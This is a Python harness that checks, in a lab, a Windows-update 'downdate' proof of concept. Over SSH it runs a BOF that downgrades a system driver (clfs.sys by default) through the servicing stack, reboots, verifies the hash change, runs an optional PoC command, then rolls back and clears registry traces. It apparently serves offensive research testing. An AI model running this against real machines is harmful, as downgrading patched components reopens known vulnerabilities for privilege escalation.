#!/usr/bin/env python3
"""downdate A/B PoC verification loop (no C2 session required — runs BOF via SSH + coff_runner).

Cycle per round:
  1. snapshot target file version + SHA-256 + OS build ("before")
  2. downdate stage (Pending.xml -> poqexec on boot) + reboot + verify downgraded version/SHA (+ optional --poc-cmd)
  3. downdate rollback (restore pre-downgrade backups) + reboot + verify exact original version/SHA (+ optional --poc-cmd)
  4. optional cleanup of stale PoqexecCmdline + `downdate unlock` (restores Windows Update services)

Evidence (JSON + BOF stdout logs) is saved under --evidence-dir.
"""
from __future__ import annotations

import argparse
import json
import subprocess
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

from pack_dd import pack_dd  # noqa: E402

DEFAULT_BOF = (
    HERE.parent / "bof" / "ObjectFiles" / "downdate.x64.o"
    if (HERE.parent / "bof" / "ObjectFiles" / "downdate.x64.o").is_file()
    else Path.home() / "github/maelstrom/modules/downdate/ObjectFiles/downdate.x64.o"
)
DEFAULT_RUNNER = (
    HERE / "bof_runner" / "run_bof_w11.py"
    if (HERE / "bof_runner" / "run_bof_w11.py").is_file()
    else Path.home() / "tools/coff-runner/run_bof_w11.py"
)


def log(msg: str) -> None:
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}", flush=True)


class LabSSH:
    def __init__(self, host: str, key: str | None):
        self.host = host
        self.key = key

    def base(self) -> list[str]:
        b = ["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no"]
        if self.key:
            b += ["-i", self.key, "-o", "IdentitiesOnly=yes"]
        return b + [self.host]

    def run(self, remote_cmd: str, timeout_s: int = 25) -> subprocess.CompletedProcess | None:
        try:
            return subprocess.run(self.base() + [remote_cmd], capture_output=True, text=True, timeout=timeout_s)
        except subprocess.TimeoutExpired:
            return None

    def ps(self, ps_code: str, retries: int = 5, timeout_s: int = 25) -> str:
        import base64
        b64 = base64.b64encode(ps_code.encode("utf-16-le")).decode()
        for _ in range(retries):
            r = self.run(f'powershell -NoProfile -EncodedCommand {b64}', timeout_s=timeout_s)
            if r is not None and r.returncode == 0 and r.stdout.strip():
                return r.stdout.strip()
            time.sleep(3)
        return ""

    def reboot_and_wait(self, evidence: dict) -> None:
        log("Rebooting target...")
        self.run("shutdown /r /t 3 /f", timeout_s=15)
        # Give it time to go down
        time.sleep(20)
        deadline = time.time() + 360
        down_seen = False
        attempts = 0
        while time.time() < deadline:
            attempts += 1
            r = self.run("hostname", timeout_s=12)
            if r is None or r.returncode != 0 or not r.stdout.strip():
                down_seen = True
                time.sleep(6)
                continue
            # SSH answered — confirm stable with a second check after 5s
            time.sleep(5)
            r2 = self.run("hostname", timeout_s=12)
            if r2 is not None and r2.returncode == 0 and r2.stdout.strip():
                log(f"SSH back up (hostname={r2.stdout.strip()}, down_seen={down_seen}, attempts={attempts})")
                time.sleep(15)  # let services/servicing settle
                evidence["reboot_attempts"] = attempts
                return
            time.sleep(5)
        raise RuntimeError("target did not come back on SSH within 360s after reboot")


def snapshot(ssh: LabSSH, target: str) -> dict:
    ps = f"""
$f = '{target}'
$v = if (Test-Path $f) {{ (Get-Item $f).VersionInfo.FileVersion }} else {{ 'MISSING' }}
$h = if (Test-Path $f) {{ (Get-FileHash -Algorithm SHA256 $f).Hash.ToLower() }} else {{ '' }}
$b = (Get-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion')
Write-Output ($v + '|' + $h + '|' + $b.CurrentBuild + '.' + $b.UBR)
"""
    out = ssh.ps(ps, retries=8, timeout_s=20)
    line = out.splitlines()[-1].strip() if out else "||"
    parts = line.split("|")
    parts += [""] * (3 - len(parts))
    return {"file": target, "version": parts[0], "sha256": parts[1], "build": parts[2]}


def run_bof(runner: Path, bof: Path, args_bytes: bytes, host: str, key: str | None, timeout_s: int, log_path: Path) -> str:
    tmp_args = Path(f"/tmp/ab_dd_{int(time.time()*1000)}.bin")
    tmp_args.write_bytes(args_bytes)
    cmd = [sys.executable, str(runner), str(bof), str(tmp_args), "--ssh-host", host, "--timeout", str(timeout_s)]
    if key:
        cmd += ["--ssh-key", key]
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout_s + 90)
        out = (p.stdout or "") + ("\n[stderr]\n" + p.stderr if p.stderr else "")
    except subprocess.TimeoutExpired as e:
        out = f"[TIMEOUT running run_bof_w11.py] {e}\n" + (e.stdout.decode(errors="replace") if isinstance(e.stdout, bytes) else str(e.stdout or ""))
    finally:
        tmp_args.unlink(missing_ok=True)
    log_path.write_text(out, encoding="utf-8")
    return out


def run_poc(ssh: LabSSH, poc_cmd: str) -> str:
    if not poc_cmd:
        return ""
    log(f"Running PoC command: {poc_cmd}")
    r = ssh.run(poc_cmd, timeout_s=120)
    return (r.stdout + "\n" + r.stderr) if r is not None else "[ssh timeout running poc-cmd]"


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--target", default=r"C:\Windows\System32\drivers\clfs.sys", help="Target component to downgrade/rollback")
    ap.add_argument("--bof", type=Path, default=DEFAULT_BOF)
    ap.add_argument("--runner", type=Path, default=DEFAULT_RUNNER)
    ap.add_argument("--ssh-host", default="w11")
    ap.add_argument("--ssh-key", default=None)
    ap.add_argument("--rounds", type=int, default=1)
    ap.add_argument("--poc-cmd", default="", help="Optional command executed on target after stage-reboot and rollback-reboot (use cmd /c ...)")
    ap.add_argument("--evidence-dir", type=Path, default=Path.home() / "Desktop/htb/downdate-lab/ab_evidence")
    ap.add_argument("--no-unlock", action="store_true", help="Skip final downdate unlock")
    ns = ap.parse_args()

    ns.evidence_dir.mkdir(parents=True, exist_ok=True)
    ssh = LabSSH(ns.ssh_host, ns.ssh_key)
    bdir = r"C:\ProgramData\downdate\backup"

    summary = {"target": ns.target, "started_utc": datetime.now(timezone.utc).isoformat(), "rounds": []}

    for rnd in range(1, ns.rounds + 1):
        rdir = ns.evidence_dir / f"round_{rnd}"
        rdir.mkdir(parents=True, exist_ok=True)
        rec: dict = {"round": rnd, "rdir": str(rdir)}
        summary["rounds"].append(rec)

        before = snapshot(ssh, ns.target)
        log(f"Before: {before}")
        rec["before"] = before

        # 1) Stage
        stage_out = run_bof(ns.runner, ns.bof, pack_dd(1, 0, 5, bdir, "", [["auto", ns.target]]),
                            ns.ssh_host, ns.ssh_key, 90, rdir / "stage_bof.log")
        rec["stage_log"] = str(rdir / "stage_bof.log")
        if "Downgrade STAGED" not in stage_out:
            log("STAGE FAILED — aborting round before reboot. See log.")
            rec["error"] = "stage failed"
            break
        plan_line = next((ln for ln in stage_out.splitlines() if "Plan:" in ln), "")
        rec["stage_plan"] = plan_line
        log(f"Staged OK: {plan_line}")

        ssh.reboot_and_wait(rec.setdefault("reboot_stage", {}))
        after_stage = snapshot(ssh, ns.target)
        log(f"After stage reboot: {after_stage}")
        rec["after_stage"] = after_stage
        rec["downgrade_verified"] = bool(after_stage["version"] and after_stage["version"] != before["version"]
                                          and after_stage["version"] != "MISSING" and after_stage["sha256"] != before["sha256"])
        rec["poc_after_stage"] = run_poc(ssh, ns.poc_cmd)

        # 2) Rollback
        rb_out = run_bof(ns.runner, ns.bof, pack_dd(2, 0, 5, bdir, "", [["auto", ns.target]]),
                         ns.ssh_host, ns.ssh_key, 90, rdir / "rollback_bof.log")
        rec["rollback_log"] = str(rdir / "rollback_bof.log")
        if "Rollback STAGED" not in rb_out:
            log("ROLLBACK STAGE FAILED — not rebooting again; investigate on target!")
            rec["error"] = "rollback stage failed"
            break
        log("Rollback staged OK, rebooting to restore...")
        ssh.reboot_and_wait(rec.setdefault("reboot_rollback", {}))
        after_rb = snapshot(ssh, ns.target)
        log(f"After rollback reboot: {after_rb}")
        rec["after_rollback"] = after_rb
        rec["rollback_verified"] = (after_rb["version"] == before["version"] and after_rb["sha256"] == before["sha256"]
                                    and after_rb["sha256"] != "")
        rec["poc_after_rollback"] = run_poc(ssh, ns.poc_cmd)

        # Clean stale PoqexecCmdline if servicing left it behind, so WU is clean
        ssh.ps("Remove-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SideBySide\\Configuration' -Name 'PoqexecCmdline' -Force -ErrorAction SilentlyContinue; Write-Output 'OK'", retries=3)

        if not ns.no_unlock:
            ul_out = run_bof(ns.runner, ns.bof, pack_dd(6, 0, 5),
                             ns.ssh_host, ns.ssh_key, 90, rdir / "unlock_bof.log")
            rec["unlock_log"] = str(rdir / "unlock_bof.log")
            rec["unlock_verified"] = "UNLOCK VERIFIED PASS" in ul_out
            log(f"Unlock verified: {rec['unlock_verified']}")

        rec["ok"] = bool(rec.get("downgrade_verified") and rec.get("rollback_verified"))
        (rdir / "result.json").write_text(json.dumps(rec, indent=2), encoding="utf-8")
        log(f"Round {rnd} {'PASS' if rec['ok'] else 'PARTIAL/FAIL'} (downgrade={rec.get('downgrade_verified')} rollback={rec.get('rollback_verified')})")
        # Save summary after each round so partial evidence is never lost
        summary["finished_utc"] = datetime.now(timezone.utc).isoformat()
        (ns.evidence_dir / "summary.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")

    summary["ok"] = bool(summary["rounds"] and all(r.get("ok") for r in summary["rounds"]))
    (ns.evidence_dir / "summary.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")
    print(json.dumps(summary, indent=2))
    return 0 if summary["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())
